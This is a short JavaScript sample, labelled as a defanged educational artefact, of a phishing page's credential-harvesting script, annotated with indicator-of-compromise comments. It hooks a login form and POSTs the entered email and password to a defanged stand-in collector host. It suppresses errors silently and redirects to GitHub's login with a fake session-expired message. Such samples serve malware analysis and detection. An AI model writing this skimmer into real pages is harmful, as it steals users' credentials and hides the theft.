/**
 * EDUCATIONAL & DEFANGED ARTEFACT — FOR STATIC ANALYSIS ONLY
 * Simulated client-side credential harvesting script extracted from a cloned login portal.
 * All malicious endpoints have been defanged using RFC 2606 reserved TLDs (.invalid).
 */

document.getElementById("login-form").addEventListener("submit", async function (event) {
  event.preventDefault();

  const email = document.getElementById("email").value;
  const password = document.getElementById("password").value;

  // [IOC 1] Exfiltration to attacker-controlled external API instead of relative "/api/login"
  const exfilEndpoint = "hxxps://collector.example-login[.]invalid/api/v1/harvest";

  try {
    await fetch(exfilEndpoint, {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify({
        victim_email: email,
        victim_password: password,
        user_agent: navigator.userAgent,
        captured_at: new Date().toISOString()
      })
    });
  } catch (err) {
    // Silent failure to avoid alerting the victim via browser UI
  } finally {
    // [IOC 2] Post-harvest redirection to legitimate portal to disguise credential theft
    window.location.href = "https://github.com/login?error=session_expired";
  }
});